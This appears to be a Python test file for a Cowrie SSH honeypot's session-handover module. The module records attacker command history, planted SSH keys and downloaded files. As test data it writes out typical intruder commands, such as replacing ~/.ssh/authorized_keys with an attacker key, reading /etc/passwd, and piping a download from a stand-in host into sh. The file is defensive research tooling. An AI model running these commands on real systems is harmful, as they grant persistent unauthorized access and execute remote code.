#!/usr/bin/env python3
import os
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import handover as H

IP = "192.168.71.129"
KEY = "ssh-rsa " + "A" * 60 + "== mdrfckr"


def state(user="test"):
    s = H.HandoverState()
    s.on_login("s1", IP, user)
    return s


def test_history_in_order_without_empty_lines():
    s = state()
    for line in ("ls", "", "uname -a", "cat /etc/passwd"):
        s.on_command("s1", line)
    assert s.export(IP, "test")["history"] == ["ls", "uname -a", "cat /etc/passwd"]


def test_planted_key_is_found_once():
    s = state("root")
    line = f'cd ~; rm -rf .ssh && mkdir .ssh && echo "{KEY}">>.ssh/authorized_keys && chmod -R go= ~/.ssh'
    s.on_command("s1", line)
    s.on_command("s1", line)
    s.on_command("s1", f'echo "{KEY}" > /tmp/k.txt')
    assert s.export(IP, "root")["keys"] == [KEY]


def test_key_only_when_the_write_worked_in_cowrie():
    k2 = KEY.replace("mdrfckr", "two")
    s = state("test")
    s.on_command("s1", f'echo "{KEY}" >> ~/.ssh/authorized_keys')
    s.on_command("s1", f'echo"{KEY}" >> ~/.ssh/authorized_keys')
    s.on_command("s1", f'echo "{KEY}" >> ~/.ssh/autjorized_keys')
    assert s.export(IP, "test")["keys"] == []
    s.on_command("s1", f'mkdir -p ~/.ssh && echo "{k2}" >> ~/.ssh/authorized_keys')
    assert s.export(IP, "test")["keys"] == [k2]
    s.on_command("s1", f'rm -rf ~/.ssh; echo "{KEY}" >> ~/.ssh/authorized_keys')
    assert s.export(IP, "test")["keys"] == [k2]
    s.on_close("s1")
    s.on_login("s2", IP, "test")
    s.on_command("s2", f'echo "{KEY}" >> /home/test/.ssh/authorized_keys')
    assert s.export(IP, "test")["keys"] == [k2]


def test_cd_and_download_targets():
    s = state()
    s.on_command("s1", "cd /tmp && wget http://x.example/a/bot.sh")
    s.on_command("s1", "cd ~; curl -o tools/s.bin http://x.example/s")
    s.on_command("s1", "wget -O- http://x.example/pipe | sh")
    s.on_command("s1", "curl http://x.example/plain")
    s.on_command("s1", "wget -P /etc http://x.example/evil")
    for url, out in (("http://x.example/a/bot.sh", "/v/1"), ("http://x.example/s", "/v/2"),
                     ("http://x.example/evil", "/v/3")):
        s.on_file("s1", {"eventid": "cowrie.session.file_download", "url": url, "outfile": out})
    files = {f["path"]: f["src"] for f in s.export(IP, "test", size_of=lambda p: 10)["files"]}
    assert files == {"/tmp/bot.sh": "/v/1", "/home/test/tools/s.bin": "/v/2"}


def test_upload_goes_to_the_working_directory():
    s = state()
    s.on_command("s1", "cd /tmp")
    s.on_file("s1", {"eventid": "cowrie.session.file_upload", "filename": "up.py", "outfile": "/v/9"})
    assert s.export(IP, "test", size_of=lambda p: 5)["files"] == [{"path": "/tmp/up.py", "src": "/v/9"}]


def test_size_limits():
    s = state()
    s.on_command("s1", "cd /tmp; wget http://h/a; wget http://h/b; wget http://h/c")
    for n in "abc":
        s.on_file("s1", {"eventid": "cowrie.session.file_download", "url": f"http://h/{n}", "outfile": f"/v/{n}"})
    size = {"/v/a": H.MAX_FILE + 1, "/v/b": H.MAX_FILE, "/v/c": None}.get
    assert [f["path"] for f in s.export(IP, "test", size_of=size)["files"]] == ["/tmp/b"]


def test_wget_flags_and_unknown_session():
    assert H.download_target(["wget", "-q", "http://h/x/"], "/tmp", "/root") == ("http://h/x/", "/tmp/index.html")
    assert H.download_target(["wget", "--output-document=../y", "http://h/x"], "/tmp/a", "/root") == ("http://h/x", "/tmp/y")
    assert H.download_target(["curl", "-O", "http://h/z.tgz"], "/root", "/root") == ("http://h/z.tgz", "/root/z.tgz")
    s = H.HandoverState()
    s.on_command("nope", "ls")
    assert s.export(IP, "test") == {"history": [], "keys": [], "files": []}
    assert H.split_commands('echo "unterminated') == []


def test_real_file_sizes():
    d = tempfile.mkdtemp()
    p = os.path.join(d, "f")
    open(p, "wb").write(b"x" * 100)
    s = state()
    s.on_command("s1", "cd /tmp && wget http://h/f")
    s.on_file("s1", {"eventid": "cowrie.session.file_download", "url": "http://h/f", "outfile": p})
    assert s.export(IP, "test", size_of=os.path.getsize)["files"] == [{"path": "/tmp/f", "src": p}]


if __name__ == "__main__":
    tests = [v for k, v in sorted(globals().items()) if k.startswith("test_")]
    for t in tests:
        t()
        print(f"  PASS {t.__name__}")
    print(f"[+] {len(tests)} tests passed")
